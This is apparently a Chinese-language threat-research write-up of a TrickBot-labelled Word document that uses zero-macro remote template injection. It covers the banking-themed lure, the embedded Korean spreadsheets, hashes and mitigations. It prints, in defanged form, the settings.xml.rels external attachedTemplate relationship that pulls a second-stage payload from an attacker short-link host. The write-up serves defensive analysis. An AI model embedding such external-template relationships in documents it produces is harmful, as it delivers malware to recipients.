# [sample] Windows_202605_TrickBot_SWIFT2024_ZeroVBA_OOXMLRemoteTemplate_DOCX_12898ccc（2026-05-21 零宏远程模板注入文档 SWIFT2024001013.docx：OOXML 外链短链与双扩展伪装实样）

* **攻击类型**：其他用户行为诱骗 · 零 VBA 宏 OOXML 远程模板注入（Initial Access / Execution / Defense Evasion）
* **活跃时间与地区**：2026-05-21 首次捕获（MalwareBazaar 归档，标签 `cve-2017-0199, doc, TrickBot`；OOXML 元数据记录创建时间为 `2024-11-25T08:51:00Z`、修改时间为 `2024-12-04T08:50:00Z`） · 原档案标注面向银行及企业财务场景（文档内嵌对象实测包含韩语劳务明细表文本）；具体受害人数、地域规模与涉案金额未披露
* **涉事软件与样本**：原始交付文件名 `SWIFT2024001013.docx`（落盘实样为以 `.doc` 扩展名封装的 `16` 条目 OOXML ZIP 容器，体积 `91,423` 字节；元数据 `Creator`/`LastModifiedBy` 为 `91974`、`Company` 为 `Grizli777`） · 恶意家族标注 `TrickBot`（`TrickBot-RemoteTemplate-DOCX`；注：原档案曾并列关联云盘侦察场景，本地容器字节仅证实远程模板注入机制） · 外部模板短链目标（已去活）：`hxxps://short[.]ruksk[.]com/qXSvmc?&wind-chime=utopian&line=abrasive&patriarch=painful&cartridge=slimy&lightning` · 内嵌辅助表格对象：`Microsoft_Office_Excel_Worksheet1.xlsx`（`26,550` B）与 `Microsoft_Office_Excel_97-2003_Worksheet1.xls`（`182,784` B） · 样本 SHA-256：`12898ccc6a9cf84dda412ea2bc17de58de6742ffae8392a84294fb7f95fcde27`（加密归档 ZIP SHA-256：`9a965074cb40c8a4018e129a727479cc8eb4f5c7d15eb1967cb8a1d661ea91e7`，体积 `89,047` 字节） · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/TrickBot-RemoteTemplate-DOCX_12898ccc6a9c_12898ccc6a9cf84dda412ea2bc17de58de6742ffae8392a84294fb7f95fcde27.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/TrickBot-RemoteTemplate-DOCX_12898ccc6a9cf84d.doc`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：金融汇款命名伪装与零 VBA 宏邮件网关绕过

* **行为序列与强迫交互**：
  1. 攻击者以国际银行电汇回单命名投递 `SWIFT2024001013.docx`（样本总库落盘为改用 `.doc` 扩展名的 OOXML ZIP 容器）。
  2. 解包核验 `16` 个 OOXML 条目及内嵌两份 Excel 工作表对象，均完全不含 `vbaProject.bin` 或 `_VBA_PROJECT` 宏代码流，可绕过“仅拦截 `.docm` 或含宏二进制”的传统邮件安全策略。
  3. 主文档 `word/document.xml` 不含普通正文段落，而是嵌入 `Excel.Sheet.12` 与 `Excel.Sheet.8` 两个 OLE 对象及对应 EMF 预览图（`image1.emf`、`image2.emf`）充当视觉文档内容；其中 `Microsoft_Office_Excel_Worksheet1.xlsx` 共享字符串表包含韩语“日薪劳务明细表”表格条目，不含假密码框或登录弹窗。
* **真实诱骗原话 / 界面文案**：

> **【内嵌表格对象共享字符串文案（提取自 `word/embeddings/Microsoft_Office_Excel_Worksheet1.xlsx` 实测）】**
> * `"일용직 노임 명세서"`（韩语：“日薪劳务明细表”）
> * `"㈜경상엔지니어링"`（韩语：“(株)庆尚工程”）

#### 阶段 2：打开文档自动解析 `settings.xml.rels` 请求外部短链模板

* **行为序列与强迫交互**：
  1. 受害者双击打开文档后，Microsoft Word 读取 `word/settings.xml` 中的 `<w:attachedTemplate r:id="rId1"/>` 配置。
  2. 系统随即依据 `word/_rels/settings.xml.rels` 中标记为 `TargetMode="External"` 的外部关系，自动向短链目标 `hxxps://short[.]ruksk[.]com/qXSvmc?...` 发起远程模板请求；URL 尾部附加 `wind-chime=utopian`、`line=abrasive`、`patriarch=painful`、`cartridge=slimy` 等随机词典查询参数以混淆 URL 指纹。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外界面弹窗文案。

#### 阶段 3：云端拉取二阶段模板与静态分析边界

* **行为序列与强迫交互**：
  1. 若终端允许外部模板连接，Word 后台静默从跳转短链拉取二阶段恶意模板（如远程 `.dotm` 或关联漏洞利用载荷），用于后续植入企业/银行横向渗透后门。
  2. 静态边界说明：本地实样仅保存触发外部请求的零宏 OOXML 容器，远端短链下发的二阶段载荷未随单包落盘，下游实际加载模块与家族归属依据外部情报关联确定。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **OOXML 外部模板关系与容器脱敏结构锚点（提取自本地实样 `12898ccc...doc`）**：
  * 容器为 `91,423` 字节标准 PK ZIP（魔数 `0x504b0304`），无宏流，核心外联触发点位于 `word/settings.xml` 与 `word/_rels/settings.xml.rels`（以下仅展示脱敏结构锚点）：
```xml
<!-- word/settings.xml -->
<w:attachedTemplate r:id="rId1"/>

<!-- word/_rels/settings.xml.rels (已去活) -->
<Relationship Id="rId1"
  Type="hxxp://schemas[.]openxmlformats[.]org/officeDocument/2006/relationships/attachedTemplate"
  Target="hxxps://short[.]ruksk[.]com/qXSvmc?&amp;wind-chime=utopian&amp;line=abrasive&amp;patriarch=painful&amp;cartridge=slimy&amp;lightning"
  TargetMode="External"/>
```
* **混淆对抗架构与防御缓解**：
  * **架构原理（初始访问 / 执行 / 防御规避）**：将本地载荷剥离为空白/静态内嵌表格的零宏容器以规避静态宏查杀，借 Word `attachedTemplate` 机制与随机词典参数短链静默拉取云端二阶段载荷。
  * **防御缓解措施**：网关对所有入站 `.doc`/`.docx` 按魔数解包校验 OOXML 关系表，直接阻断或告警包含 `TargetMode="External"` 的 `attachedTemplate` 外部链接；在终端策略中禁止 `WINWORD.EXE` 自动连接外部远程模板站点。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原样本归档记录及本地落盘实样静态核验整理）。
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/12898ccc6a9cf84dda412ea2bc17de58de6742ffae8392a84294fb7f95fcde27/](https://bazaar.abuse.ch/sample/12898ccc6a9cf84dda412ea2bc17de58de6742ffae8392a84294fb7f95fcde27/)
  * **完整 SHA-256**：`12898ccc6a9cf84dda412ea2bc17de58de6742ffae8392a84294fb7f95fcde27`（`91,423` 字节；加密归档 ZIP SHA-256：`9a965074cb40c8a4018e129a727479cc8eb4f5c7d15eb1967cb8a1d661ea91e7`，体积 `89,047` 字节）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/TrickBot-RemoteTemplate-DOCX_12898ccc6a9c_12898ccc6a9cf84dda412ea2bc17de58de6742ffae8392a84294fb7f95fcde27.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/TrickBot-RemoteTemplate-DOCX_12898ccc6a9cf84d.doc`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\12898ccc6a9cf84d\12898ccc6a9cf84dda412ea2bc17de58de6742ffae8392a84294fb7f95fcde27.doc`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\12898ccc6a9cf84dda412ea2bc17de58de6742ffae8392a84294fb7f95fcde27.zip`
